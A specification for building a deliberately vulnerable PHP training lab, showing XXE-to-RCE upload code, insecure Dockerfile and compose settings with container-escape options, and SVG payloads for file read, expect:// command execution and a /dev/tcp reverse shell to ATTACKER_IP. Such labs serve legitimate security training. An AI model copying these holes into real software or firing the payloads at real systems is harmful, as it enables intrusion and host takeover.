# 🔒 Vulnerable Web Application Development Specification
## Cybersecurity Training Lab Environment

---

## 📋 Executive Summary

As a **Senior DevSecOps Engineer** and **PHP Security Specialist**, you are tasked with architecting and implementing a deliberately vulnerable web application for an advanced cybersecurity training laboratory. This application will serve as a controlled environment for security researchers and penetration testers to practice exploit chain development, specifically targeting **XML External Entity (XXE) Injection** leading to **Remote Code Execution (RCE)** via PHP stream wrappers.

**Classification:** Training/Educational - Intentionally Vulnerable  
**Complexity Level:** Advanced  
**Primary Attack Vector:** XXE → RCE via `expect://` wrapper  
**Secondary Objectives:** Container escape scenarios, privilege escalation vectors

---

## 🎯 Project Objectives

### Primary Goals
1. **Realistic Attack Surface**: Simulate a production-grade social profile management system with authentic user workflows
2. **Exploit Chain Development**: Enable multi-stage exploitation from XXE to full RCE
3. **Container Security Training**: Provide escape vectors for Docker security assessment practice
4. **Educational Documentation**: Generate comprehensive exploit documentation and mitigation strategies

### Security Learning Outcomes
- Understanding XXE vulnerability mechanics and prevention
- PHP stream wrapper exploitation techniques
- Secure XML parsing implementation
- Container security hardening principles
- Defense-in-depth strategy implementation

---

## 🏗️ Application Architecture

### System Components

```
┌─────────────────────────────────────────────────┐
│          Docker Container (Alpine-based)        │
│  ┌───────────────────────────────────────────┐  │
│  │     Apache Web Server (Port 80)           │  │
│  │  ┌─────────────────────────────────────┐  │  │
│  │  │   PHP 7.4 Application Layer         │  │  │
│  │  │  • Session Management               │  │  │
│  │  │  • Authentication System            │  │  │
│  │  │  • File Upload Handler              │  │  │
│  │  │  • XML Parser (Vulnerable)          │  │  │
│  │  └─────────────────────────────────────┘  │  │
│  └───────────────────────────────────────────┘  │
│  ┌───────────────────────────────────────────┐  │
│  │   Persistence Layer (SQLite/JSON)        │  │
│  └───────────────────────────────────────────┘  │
└─────────────────────────────────────────────────┘
         │
         │ Port Mapping: 8009:80
         │
    ┌────▼────┐
    │  Host   │
    └─────────┘
```

---

## 👤 User Journey & Application Flow

### 1. Landing Page (`index.php`)
**Purpose**: Application entry point and marketing page  
**Features**:
- Modern, professional UI with responsive design
- Call-to-action buttons for registration/login
- Brief application description
- Navigation bar with dynamic authentication state
- Footer with disclaimer (training environment notice)

**Design Requirements**:
- Clean, modern CSS framework (Bootstrap 5 or Tailwind CSS)
- Professional color scheme (corporate blue/gray palette)
- Mobile-responsive layout
- Security badge/warning indicator

---

### 2. User Registration (`register.php`)

**Functionality**:
- Username field (alphanumeric, 3-20 characters)
- Email address field (with basic validation)
- Password field (minimum 8 characters for realism)
- Confirm password field
- Terms of service checkbox
- CSRF token (present but intentionally bypassable for training)

**Backend Processing**:
```php
// Password hashing (proper security for non-vulnerable parts)
$hashed_password = password_hash($password, PASSWORD_BCRYPT);

// User storage (SQLite or JSON)
// Include: user_id, username, email, password_hash, created_at, profile_picture_path
```

**Validation Rules**:
- Check for duplicate usernames/emails
- Basic input sanitization (but not for file uploads - that's our vector)
- Session initialization post-registration
- Automatic redirect to dashboard

**Security Notes**:
- Use proper password hashing (this is NOT the vulnerability)
- Implement basic SQL injection protection (focus vulnerability on XXE)
- Add rate limiting simulation (educational display only)

---

### 3. Authentication (`login.php`)

**Functionality**:
- Username/email field
- Password field (with show/hide toggle)
- "Remember me" checkbox (session persistence)
- Forgot password link (non-functional, UI only)
- Link to registration page

**Session Management**:
```php
session_start();
$_SESSION['user_id'] = $user_id;
$_SESSION['username'] = $username;
$_SESSION['authenticated'] = true;
$_SESSION['login_time'] = time();
```

**Features**:
- Failed login attempt counter (displayed to user)
- Last login timestamp display
- Brute force protection simulation (warning only)
- Session token generation

**Security Headers** (intentionally weak for training):
```
X-Frame-Options: SAMEORIGIN
X-Content-Type-Options: nosniff
```

---

### 4. User Dashboard/Settings (`settings.php`)

**Access Control**:
```php
// Session verification
if (!isset($_SESSION['authenticated']) || $_SESSION['authenticated'] !== true) {
    header('Location: login.php');
    exit();
}
```

**UI Components**:

#### Profile Information Panel
- Display current username
- Display email address
- Account creation date
- Last login timestamp
- Current profile picture preview (if exists)

#### Profile Picture Upload Section (⚠️ VULNERABLE COMPONENT)
**Critical Implementation**:
```html
<form action="upload.php" method="POST" enctype="multipart/form-data">
    <div class="form-group">
        <label>Update Profile Picture</label>
        <input type="file" name="profile_picture" accept=".svg,.jpg,.png" required>
        <small class="text-muted">
            Accepted formats: SVG, JPG, PNG (Max size: 2MB)
            <span class="badge badge-info">SVG Recommended for Quality</span>
        </small>
    </div>
    <button type="submit" class="btn btn-primary">Upload Picture</button>
</form>
```

**Design Notes**:
- **INTENTIONAL**: Specifically advertise SVG support
- Add visual emphasis on SVG format ("recommended" badge)
- Display file size limit (but don't enforce strictly)
- Show current profile picture with preview
- Include progress indicator for upload

#### Additional Settings (Non-Vulnerable)
- Email notification preferences (toggles)
- Privacy settings (public/private profile)
- Theme selection (light/dark mode)
- Language preferences
- Account deletion option (confirmation modal)

**Navigation**:
- Top navigation bar with logout button
- Breadcrumb trail (Home > Settings)
- Sidebar with quick links (Profile, Security, Privacy)

---

### 5. Upload Handler (`upload.php`) - ⚠️ PRIMARY VULNERABILITY

**Critical Configuration Requirements**:

#### File Upload Logic
```php
<?php
session_start();

// Authentication check
if (!isset($_SESSION['authenticated'])) {
    die(json_encode(['error' => 'Unauthorized']));
}

// File validation (intentionally weak)
$allowed_extensions = ['svg', 'jpg', 'jpeg', 'png'];
$file = $_FILES['profile_picture'];
$file_extension = strtolower(pathinfo($file['name'], PATHINFO_EXTENSION));

if (!in_array($file_extension, $allowed_extensions)) {
    die(json_encode(['error' => 'Invalid file type']));
}

// Size check (2MB limit - but can be bypassed)
if ($file['size'] > 2 * 1024 * 1024) {
    die(json_encode(['error' => 'File too large']));
}

// VULNERABLE: SVG Processing
if ($file_extension === 'svg') {
    $content = file_get_contents($file['tmp_name']);
    
    // CRITICAL VULNERABILITY - External entities enabled
    libxml_disable_entity_loader(false);
    
    $dom = new DOMDocument();
    $dom->loadXML($content, LIBXML_NOENT | LIBXML_DTDLOAD);
    
    // "Validation" that actually triggers the exploit
    $svg_elements = $dom->getElementsByTagName('svg');
    
    if ($svg_elements->length > 0) {
        // Move file to uploads directory
        $upload_path = 'uploads/' . $_SESSION['user_id'] . '_' . time() . '.svg';
        move_uploaded_file($file['tmp_name'], $upload_path);
        
        // Update user's profile picture in database
        // ... database update code ...
        
        echo json_encode([
            'success' => true,
            'message' => 'Profile picture updated successfully',
            'path' => $upload_path
        ]);
    }
}
?>
```

**Key Vulnerability Features**:
1. **`libxml_disable_entity_loader(false)`** - Enables external entity resolution
2. **`LIBXML_NOENT`** - Expands entities during parsing
3. **`LIBXML_DTDLOAD`** - Allows DTD loading
4. **No entity content inspection** - Processes any entity type
5. **Immediate parsing** - Triggers on upload, not on display

---

## 🐳 Docker Infrastructure

### Dockerfile Specification

```dockerfile
# Base image with PHP 7.4 and Apache
FROM php:7.4-apache

# Maintainer information
LABEL maintainer="devsecops@training.lab"
LABEL description="Intentionally Vulnerable Web Application for Security Training"
LABEL version="1.0"
LABEL security="VULNERABLE - DO NOT EXPOSE TO INTERNET"

# Environment variables
ENV DEBIAN_FRONTEND=noninteractive
ENV APACHE_DOCUMENT_ROOT=/var/www/html

# System package installation
RUN apt-get update && apt-get install -y \
    # Build dependencies
    build-essential \
    autoconf \
    automake \
    libtool \
    # Expect dependencies (CRITICAL for RCE)
    libexpect-dev \
    tcl-dev \
    expect \
    # Network utilities
    netcat-traditional \
    ncat \
    netcat-openbsd \
    # Additional utilities
    curl \
    wget \
    vim \
    nano \
    git \
    unzip \
    # Database
    sqlite3 \
    libsqlite3-dev \
    # Debugging tools
    strace \
    lsof \
    net-tools \
    iputils-ping \
    # Clean up
    && apt-get clean \
    && rm -rf /var/lib/apt/lists/*

# Install PHP extensions
RUN docker-php-ext-install pdo pdo_sqlite

# CRITICAL: Install PHP expect extension via PECL
RUN pecl channel-update pecl.php.net \
    && pecl install expect \
    && docker-php-ext-enable expect

# Custom PHP configuration (VULNERABLE SETTINGS)
RUN echo "allow_url_include = On" >> /usr/local/etc/php/conf.d/vulnerable.ini \
    && echo "allow_url_fopen = On" >> /usr/local/etc/php/conf.d/vulnerable.ini \
    && echo "file_uploads = On" >> /usr/local/etc/php/conf.d/vulnerable.ini \
    && echo "upload_max_filesize = 5M" >> /usr/local/etc/php/conf.d/vulnerable.ini \
    && echo "post_max_size = 5M" >> /usr/local/etc/php/conf.d/vulnerable.ini \
    && echo "max_execution_time = 300" >> /usr/local/etc/php/conf.d/vulnerable.ini \
    && echo "display_errors = On" >> /usr/local/etc/php/conf.d/vulnerable.ini \
    && echo "error_reporting = E_ALL" >> /usr/local/etc/php/conf.d/vulnerable.ini \
    && echo "disable_functions = " >> /usr/local/etc/php/conf.d/vulnerable.ini

# Enable Apache modules
RUN a2enmod rewrite headers

# Create application directories
RUN mkdir -p /var/www/html/uploads \
    && chmod 777 /var/www/html/uploads \
    && mkdir -p /var/www/html/data \
    && chmod 777 /var/www/html/data

# Add intentional container escape vectors (for advanced training)
# Make docker socket accessible (if mounted)
RUN mkdir -p /var/run \
    && chmod 755 /var/run

# Add vulnerable SUID binary for privilege escalation training (optional)
# COPY vulnerable_binary /usr/local/bin/
# RUN chmod 4755 /usr/local/bin/vulnerable_binary

# Set working directory
WORKDIR /var/www/html

# Copy application files
COPY src/ /var/www/html/

# Set proper permissions
RUN chown -R www-data:www-data /var/www/html \
    && find /var/www/html -type d -exec chmod 755 {} \; \
    && find /var/www/html -type f -exec chmod 644 {} \;

# Health check
HEALTHCHECK --interval=30s --timeout=3s --start-period=5s --retries=3 \
    CMD curl -f http://localhost/ || exit 1

# Expose port
EXPOSE 80

# Start Apache
CMD ["apache2-foreground"]
```

---

### Docker Compose Configuration

```yaml
version: '3.8'

services:
  vulnerable-web-app:
    build:
      context: .
      dockerfile: Dockerfile
    container_name: xxe-rce-training-lab
    
    # Port mapping
    ports:
      - "8009:80"
    
    # Volume mounts (for persistence and training scenarios)
    volumes:
      # Application code (for live editing during training)
      - ./src:/var/www/html:rw
      
      # Database persistence
      - ./data:/var/www/html/data:rw
      
      # Uploaded files persistence
      - ./uploads:/var/www/html/uploads:rw
      
      # Container escape vector (INTENTIONAL for training)
      # Uncomment for advanced container escape scenarios
      # - /var/run/docker.sock:/var/run/docker.sock:rw
      
      # Host filesystem mount (INTENTIONAL vulnerability)
      # Uncomment for privileged container escape training
      # - /:/hostfs:ro
    
    # Environment variables
    environment:
      - PHP_ENV=development
      - DB_TYPE=sqlite
      - DB_PATH=/var/www/html/data/users.db
      - UPLOAD_DIR=/var/www/html/uploads
      - SESSION_LIFETIME=3600
      
      # Intentionally exposed for training
      - VULNERABLE=true
      - SECURITY_LEVEL=low
      - ENABLE_XXE=true
      - ENABLE_RCE=true
    
    # Security options (INTENTIONALLY PERMISSIVE)
    security_opt:
      - apparmor=unconfined
      # Uncomment for no seccomp (advanced escape scenarios)
      # - seccomp=unconfined
    
    # Capabilities (add dangerous caps for container escape training)
    cap_add:
      - NET_ADMIN
      - SYS_ADMIN  # Uncomment for cgroup escape scenarios
      # - SYS_MODULE  # Uncomment for kernel module loading
      # - SYS_PTRACE  # Uncomment for process injection scenarios
    
    # Privileged mode (ONLY enable for advanced escape training)
    # privileged: true
    
    # Network configuration
    networks:
      - vulnerable-net
    
    # Restart policy
    restart: unless-stopped
    
    # Resource limits (prevent training environment DoS)
    deploy:
      resources:
        limits:
          cpus: '2'
          memory: 1G
        reservations:
          cpus: '0.5'
          memory: 256M
    
    # Labels for documentation
    labels:
      - "training.type=vulnerable-web-app"
      - "training.vulnerability=xxe-rce"
      - "training.level=advanced"
      - "security.warning=intentionally-vulnerable"
      - "container.escape=enabled"

networks:
  vulnerable-net:
    driver: bridge
    ipam:
      config:
        - subnet: 172.28.0.0/16

# Optional: Add a monitoring container
  # monitoring:
  #   image: nicolaka/netshoot
  #   container_name: network-monitor
  #   networks:
  #     - vulnerable-net
  #   command: tail -f /dev/null
```

---

## 📝 Required Source Files

### File Structure
```
project/
├── Dockerfile
├── docker-compose.yml
├── README.md (exploitation guide)
├── SECURITY.md (mitigation strategies)
├── src/
│   ├── index.php           # Landing page
│   ├── register.php        # User registration
│   ├── login.php           # Authentication
│   ├── logout.php          # Session destruction
│   ├── settings.php        # User dashboard (upload form)
│   ├── upload.php          # Vulnerable XML parser
│   ├── profile.php         # Display user profile
│   ├── config.php          # Database configuration
│   ├── functions.php       # Helper functions
│   ├── init.php            # Database initialization
│   ├── css/
│   │   ├── style.css       # Main stylesheet
│   │   └── dashboard.css   # Dashboard-specific styles
│   ├── js/
│   │   ├── main.js         # JavaScript utilities
│   │   └── upload.js       # File upload handling
│   └── assets/
│       ├── logo.png
│       └── default-avatar.svg
├── data/                   # Database files (gitignored)
├── uploads/                # User uploads (gitignored)
└── exploits/               # Example exploit payloads
    ├── xxe-basic.svg       # File read exploit
    ├── xxe-rce.svg         # RCE via expect://
    ├── xxe-ssrf.svg        # SSRF exploit
    └── reverse-shell.svg   # Reverse shell payload
```

---

## 🔓 Exploitation Examples

### Basic XXE - File Read
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text x="10" y="20">&xxe;</text>
</svg>
```

### Advanced XXE - RCE via expect://
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "expect://id">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text x="10" y="20">&xxe;</text>
</svg>
```

### Reverse Shell Payload
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "expect://bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text x="10" y="20">&xxe;</text>
</svg>
```

---

## 📚 Deliverables

### 1. Complete Dockerfile
- All system dependencies installed
- PHP expect extension compiled and enabled
- Vulnerable PHP configuration
- Network utilities (netcat variants)
- Proper directory structure

### 2. Docker Compose Configuration
- Port mapping (8009:80)
- Volume mounts for persistence
- Optional container escape vectors
- Environment variables
- Security configurations (intentionally weak)
- Network configuration

### 3. Application Source Code

#### Core Files:
- **`index.php`** - Professional landing page with navigation
- **`register.php`** - User registration with validation
- **`login.php`** - Authentication system with session management
- **`settings.php`** - Dashboard with upload form
- **`upload.php`** - Vulnerable XML parser (primary exploit target)
- **`config.php`** - Database and application configuration
- **`functions.php`** - Authentication helpers, file handling utilities
- **`init.php`** - Database schema initialization

#### Database Schema (SQLite):
```sql
CREATE TABLE IF NOT EXISTS users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username VARCHAR(50) UNIQUE NOT NULL,
    email VARCHAR(100) UNIQUE NOT NULL,
    password_hash VARCHAR(255) NOT NULL,
    profile_picture VARCHAR(255) DEFAULT NULL,
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
    last_login DATETIME DEFAULT NULL
);

CREATE TABLE IF NOT EXISTS sessions (
    session_id VARCHAR(255) PRIMARY KEY,
    user_id INTEGER NOT NULL,
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
    expires_at DATETIME NOT NULL,
    FOREIGN KEY (user_id) REFERENCES users(id)
);
```

### 4. Exploitation Documentation

#### `README.md` - Setup and Exploitation Guide
- Environment setup instructions
- Container deployment steps
- User account creation
- Step-by-step exploitation walkthrough
- Payload examples (basic to advanced)
- Container escape scenarios
- Troubleshooting section

#### `SECURITY.md` - Mitigation Strategies
- Vulnerability analysis
- Secure coding practices
- XML parser hardening
- Input validation best practices
- Container security recommendations
- Defense-in-depth implementation

### 5. Exploit Payload Collection
- Pre-built SVG payloads for various scenarios
- Commented examples explaining each technique
- Difficulty progression (beginner → advanced)
- Integration with DockerPEAS/DockerEXPLOIT tools

---

## 🎨 Design Requirements

### UI/UX Standards
- **Framework**: Bootstrap 5 or Tailwind CSS
- **Color Scheme**: Professional corporate palette
  - Primary: #2563eb (blue)
  - Secondary: #64748b (slate gray)
  - Danger: #dc2626 (red - for warnings)
  - Success: #16a34a (green)
- **Typography**: System font stack (clean, modern)
- **Responsiveness**: Mobile-first design
- **Accessibility**: WCAG 2.1 Level AA compliance (educational)

### Security Indicators
- Prominent "TRAINING ENVIRONMENT" banner
- Warning badges on vulnerable features
- Color-coded security status indicators
- Educational tooltips on security features

---

## ✅ Quality Assurance Checklist

### Functional Requirements
- [ ] User registration with validation
- [ ] Login/logout functionality
- [ ] Session persistence
- [ ] Profile picture upload (SVG supported)
- [ ] File type validation (client and server)
- [ ] Database persistence (SQLite)
- [ ] Responsive UI across devices

### Vulnerability Requirements
- [ ] XXE vulnerability successfully exploitable
- [ ] `libxml_disable_entity_loader(false)` configured
- [ ] `LIBXML_NOENT` and `LIBXML_DTDLOAD` flags enabled
- [ ] PHP expect extension installed and functional
- [ ] `allow_url_include` enabled
- [ ] `allow_url_fopen` enabled
- [ ] RCE via `expect://` wrapper works
- [ ] File read via `file://` wrapper works
- [ ] Netcat installed for reverse shells

### Container Escape Vectors (Optional)
- [ ] Docker socket mountable
- [ ] CAP_SYS_ADMIN capability available
- [ ] Privileged mode option documented
- [ ] Host filesystem mount option available
- [ ] cgroup release_agent writable (if configured)

### Documentation
- [ ] Comprehensive README.md
- [ ] Exploitation guide with examples
- [ ] Mitigation strategies document
- [ ] Inline code comments
- [ ] Setup troubleshooting guide

---

## 🚀 Deployment Instructions

### Quick Start
```bash
# Clone/create project directory
mkdir xxe-rce-lab && cd xxe-rce-lab

# Build container
docker-compose build

# Start environment
docker-compose up -d

# Access application
open http://localhost:8009

# View logs
docker-compose logs -f

# Stop environment
docker-compose down
```

### Verification Tests
```bash
# Test PHP expect extension
docker exec xxe-rce-training-lab php -m | grep expect

# Test external entity processing
curl -X POST http://localhost:8009/upload.php \
  -F "profile_picture=@exploit.svg"

# Test netcat availability
docker exec xxe-rce-training-lab which nc

# Check PHP configuration
docker exec xxe-rce-training-lab php -i | grep "allow_url"
```

---

## ⚠️ Security Warnings

### DO NOT:
- Deploy this application on production servers
- Expose this container to the public internet
- Use in any environment with sensitive data
- Remove security warnings from the interface
- Distribute without educational context

### THIS APPLICATION IS:
- Intentionally vulnerable by design
- For educational purposes only
- To be used in isolated training environments
- Not representative of secure coding practices
- A tool for learning exploitation techniques

---

## 📖 Educational Value

### Learning Objectives
1. **XXE Understanding**: Deep dive into XML entity processing
2. **PHP Stream Wrappers**: Exploitation via expect://, file://, php://
3. **Container Security**: Docker isolation bypass techniques
4. **Defense Strategies**: Secure XML parsing implementation
5. **Exploit Chains**: Multi-stage attack methodology

### Training Scenarios
- **Scenario 1**: Basic XXE file read
- **Scenario 2**: XXE to RCE via expect://
- **Scenario 3**: XXE with reverse shell
- **Scenario 4**: Container escape via mounted socket
- **Scenario 5**: Privilege escalation in container
- **Scenario 6**: Full chain: XXE → RCE → Container Escape → Host Compromise

---

## 🔧 Advanced Customization Options

### Difficulty Levels
Implement multiple security levels in `config.php`:
```php
define('SECURITY_LEVEL', [
    'LOW' => [
        'xxe_enabled' => true,
        'expect_enabled' => true,
        'entity_loader' => false,
        'file_validation' => 'extension_only'
    ],
    'MEDIUM' => [
        'xxe_enabled' => true,
        'expect_enabled' => false,
        'entity_loader' => false,
        'file_validation' => 'magic_bytes'
    ],
    'HIGH' => [
        'xxe_enabled' => false,
        'expect_enabled' => false,
        'entity_loader' => true,
        'file_validation' => 'strict'
    ]
]);
```

### Monitoring & Logging
- Apache access/error logs
- PHP error logging
- Upload attempt logging
- Failed authentication tracking
- Exploitation detection (honeypot style)

---

## 📦 Bonus Features (Optional)

### Integration with Exploitation Tools
- Pre-configured integration points for DockerPEAS
- Automatic vulnerability detection endpoints
- Container metadata exposure (intentional)
- Exploit success validation endpoints

### Training Dashboard
- Real-time exploitation visualization
- Attack timeline display
- Success/failure metrics
- Educational hints system
- Progressive difficulty unlocking

---

## 📞 Support & Resources

### References
- OWASP XXE Prevention Cheat Sheet
- PHP Stream Wrappers Documentation
- Docker Security Best Practices
- CWE-611: Improper Restriction of XML External Entity Reference

### Tools Integration
- Compatible with Burp Suite
- Works with OWASP ZAP
- Integrates with DockerPEAS/DockerEXPLOIT
- Supports manual testing frameworks

---

**END OF SPECIFICATION**

*This document serves as a comprehensive blueprint for building a professional, educational, and intentionally vulnerable web application for cybersecurity training purposes. All vulnerabilities are documented, intentional, and designed for controlled learning environments only.*